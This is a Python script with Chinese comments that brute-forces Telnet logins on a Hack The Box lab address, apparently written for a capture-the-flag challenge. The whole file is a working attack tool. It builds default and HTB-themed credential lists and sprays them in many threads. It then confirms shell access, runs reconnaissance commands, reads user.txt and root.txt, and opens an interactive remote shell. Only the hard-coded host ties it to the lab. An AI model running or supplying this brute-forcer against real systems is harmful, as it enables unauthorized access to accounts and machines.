#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""
快速Telnet暴力破解 - 多线程版本
"""

import socket
import time
import threading
from queue import Queue
from concurrent.futures import ThreadPoolExecutor, as_completed

# 全局变量
found_credentials = None
stop_flag = False
lock = threading.Lock()

def try_login(host, port, username, password, timeout=5):
    """尝试登录"""
    global found_credentials, stop_flag
    
    if stop_flag:
        return False, None, None
    
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(timeout)
        sock.connect((host, port))
        
        # 读取欢迎信息
        time.sleep(0.3)
        try:
            sock.recv(4096)
        except:
            pass
        
        # 发送用户名
        sock.send((username + "\n").encode('utf-8'))
        time.sleep(0.3)
        
        # 读取密码提示
        try:
            sock.recv(4096)
        except:
            pass
        
        # 发送密码
        sock.send((password + "\n").encode('utf-8'))
        time.sleep(1)
        
        # 读取响应
        try:
            response = sock.recv(4096).decode('utf-8', errors='ignore')
        except:
            response = ""
        
        # 检查登录结果
        if "incorrect" in response.lower() or "failed" in response.lower() or "denied" in response.lower():
            sock.close()
            return False, None, None
        
        # 验证登录成功
        sock.send(b"id\n")
        time.sleep(0.5)
        
        try:
            verify = sock.recv(4096).decode('utf-8', errors='ignore')
            if "uid=" in verify or "$" in verify or "#" in verify:
                with lock:
                    if not found_credentials:
                        found_credentials = (username, password, sock)
                        stop_flag = True
                return True, username, password
        except:
            pass
        
        sock.close()
        return False, None, None
        
    except Exception as e:
        return False, None, None

def worker(host, port, credentials_queue, results):
    """工作线程"""
    while not stop_flag:
        try:
            username, password = credentials_queue.get(timeout=1)
            
            if stop_flag:
                credentials_queue.task_done()
                break
            
            success, user, pwd = try_login(host, port, username, password)
            
            pwd_display = pwd if pwd else "(空)"
            
            with lock:
                if success:
                    print(f"\n✅ 成功! {user}:{pwd_display}")
                    results.append((user, pwd))
                else:
                    print(f"❌ {user}:{pwd_display}", end=" ", flush=True)
            
            credentials_queue.task_done()
            
        except:
            break

def generate_passwords():
    """生成密码列表"""
    passwords = []
    
    # 1. 空密码（最常见）
    passwords.append("")
    
    # 2. 常见默认密码
    common = [
        "root", "toor", "admin", "password", "123456", "12345", "1234", "123",
        "pass", "passwd", "pwd", "test", "guest", "user", "changeme",
        "default", "letmein", "welcome", "qwerty", "abc123", "monkey",
        "dragon", "master", "sunshine", "princess", "football", "shadow",
        "michael", "jennifer", "111111", "000000", "654321", "superman",
        "batman", "trustno1", "starwars", "password1", "password123",
        "admin123", "root123", "test123", "demo", "sample", "example"
    ]
    passwords.extend(common)
    
    # 3. 数字组合
    for i in range(10):
        passwords.append(str(i) * 4)  # 0000, 1111, ...
        passwords.append(str(i) * 6)  # 000000, 111111, ...
    
    # 4. 年份
    for year in range(2000, 2025):
        passwords.append(str(year))
    
    # 5. 常见模式
    patterns = [
        "P@ssw0rd", "P@ssword", "Passw0rd", "Password1", "Password123",
        "Admin123", "Root123", "Test123", "Welcome1", "Welcome123",
        "Qwerty123", "Abc123", "123Abc", "123abc", "abc123"
    ]
    passwords.extend(patterns)
    
    # 6. HTB特定
    htb_passwords = [
        "megatron", "optimus", "bumblebee", "starscream", "soundwave",
        "ironhide", "ratchet", "jazz", "prowl", "wheeljack",
        "hackthebox", "htb", "pwned", "owned", "hacked"
    ]
    passwords.extend(htb_passwords)
    
    # 7. 键盘模式
    keyboard = [
        "qwerty", "asdfgh", "zxcvbn", "qwertyuiop", "asdfghjkl",
        "1qaz2wsx", "1q2w3e4r", "qazwsx", "qweasd", "zaq12wsx"
    ]
    passwords.extend(keyboard)
    
    # 8. 月份和季节
    months = ["january", "february", "march", "april", "may", "june",
              "july", "august", "september", "october", "november", "december"]
    passwords.extend(months)
    passwords.extend(["spring", "summer", "autumn", "winter"])
    
    # 9. 颜色
    colors = ["red", "blue", "green", "yellow", "black", "white", "orange", "purple"]
    passwords.extend(colors)
    
    # 10. 动物
    animals = ["cat", "dog", "bird", "fish", "lion", "tiger", "bear", "wolf"]
    passwords.extend(animals)
    
    return list(set(passwords))  # 去重

def generate_usernames():
    """生成用户名列表"""
    usernames = [
        # 标准用户
        "root", "admin", "administrator", "user", "guest", "test",
        "support", "backup", "operator", "service", "daemon",
        
        # 系统用户
        "sys", "system", "sysadmin", "superuser", "su",
        
        # HTB常见
        "megatron", "optimus", "bumblebee", "starscream",
        "htb", "hackthebox", "player", "user1", "user2",
        
        # 其他常见
        "demo", "sample", "example", "default", "public",
        "ftp", "www", "web", "mail", "postmaster"
    ]
    
    return usernames

def fast_brute_force(host, port, max_threads=20):
    """快速多线程暴力破解"""
    global found_credentials, stop_flag
    
    print("=" * 80)
    print("🚀 快速Telnet暴力破解")
    print("=" * 80)
    print()
    print(f"[*] 目标: {host}:{port}")
    print(f"[*] 线程数: {max_threads}")
    print()
    
    # 生成凭据
    usernames = generate_usernames()
    passwords = generate_passwords()
    
    print(f"[*] 用户名: {len(usernames)} 个")
    print(f"[*] 密码: {len(passwords)} 个")
    print(f"[*] 总组合: {len(usernames) * len(passwords)} 组")
    print()
    print("[*] 开始暴力破解...")
    print()
    
    # 创建凭据队列
    credentials_queue = Queue()
    for username in usernames:
        for password in passwords:
            credentials_queue.put((username, password))
    
    # 创建工作线程
    results = []
    threads = []
    
    for i in range(max_threads):
        t = threading.Thread(target=worker, args=(host, port, credentials_queue, results))
        t.daemon = True
        t.start()
        threads.append(t)
    
    # 等待完成
    try:
        credentials_queue.join()
    except KeyboardInterrupt:
        print("\n\n[*] 用户中断")
        stop_flag = True
    
    # 等待所有线程结束
    for t in threads:
        t.join(timeout=1)
    
    print()
    print()
    print("=" * 80)
    
    if found_credentials:
        username, password, sock = found_credentials
        pwd_display = password if password else "(空密码)"
        
        print("🎉 暴力破解成功!")
        print("=" * 80)
        print()
        print(f"凭据: {username}:{pwd_display}")
        print()
        
        return True, username, password, sock
    else:
        print("❌ 暴力破解失败")
        print("=" * 80)
        print()
        print(f"尝试了 {len(usernames) * len(passwords)} 组凭据")
        print("所有凭据都失败了")
        print()
        
        return False, None, None, None

def execute_commands(sock, commands):
    """执行命令"""
    print("=" * 80)
    print("📊 执行命令")
    print("=" * 80)
    print()
    
    for cmd in commands:
        print(f"$ {cmd}")
        sock.send((cmd + "\n").encode('utf-8'))
        time.sleep(1)
        
        try:
            output = sock.recv(8192).decode('utf-8', errors='ignore')
            print(output)
        except:
            print("(无输出)")
        
        print()

def main():
    host = "10.129.98.72"
    port = 23
    max_threads = 30  # 30个线程并发
    
    print()
    print("🎯 HTB Telnet快速暴力破解")
    print()
    
    # 暴力破解
    success, username, password, sock = fast_brute_force(host, port, max_threads)
    
    if not success:
        print("[-] 攻击失败")
        return
    
    # 执行命令
    commands = [
        "whoami",
        "id",
        "uname -a",
        "hostname",
        "pwd",
        "ls -la",
        "find / -name 'user.txt' 2>/dev/null",
        "find / -name 'root.txt' 2>/dev/null",
        "cat /home/*/user.txt 2>/dev/null",
        "cat /root/root.txt 2>/dev/null",
    ]
    
    execute_commands(sock, commands)
    
    # 交互模式
    print("=" * 80)
    print("🎮 进入交互模式")
    print("=" * 80)
    print()
    print("[*] 输入命令，按Ctrl+C退出")
    print()
    
    try:
        while True:
            cmd = input("$ ")
            if cmd.strip():
                sock.send((cmd + "\n").encode('utf-8'))
                time.sleep(0.5)
                
                try:
                    output = sock.recv(8192).decode('utf-8', errors='ignore')
                    print(output)
                except:
                    pass
    except KeyboardInterrupt:
        print("\n[*] 退出")
    
    sock.close()

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n\n[*] 用户中断")
        stop_flag = True
    except Exception as e:
        print(f"\n[-] 错误: {e}")
        import traceback
        traceback.print_exc()
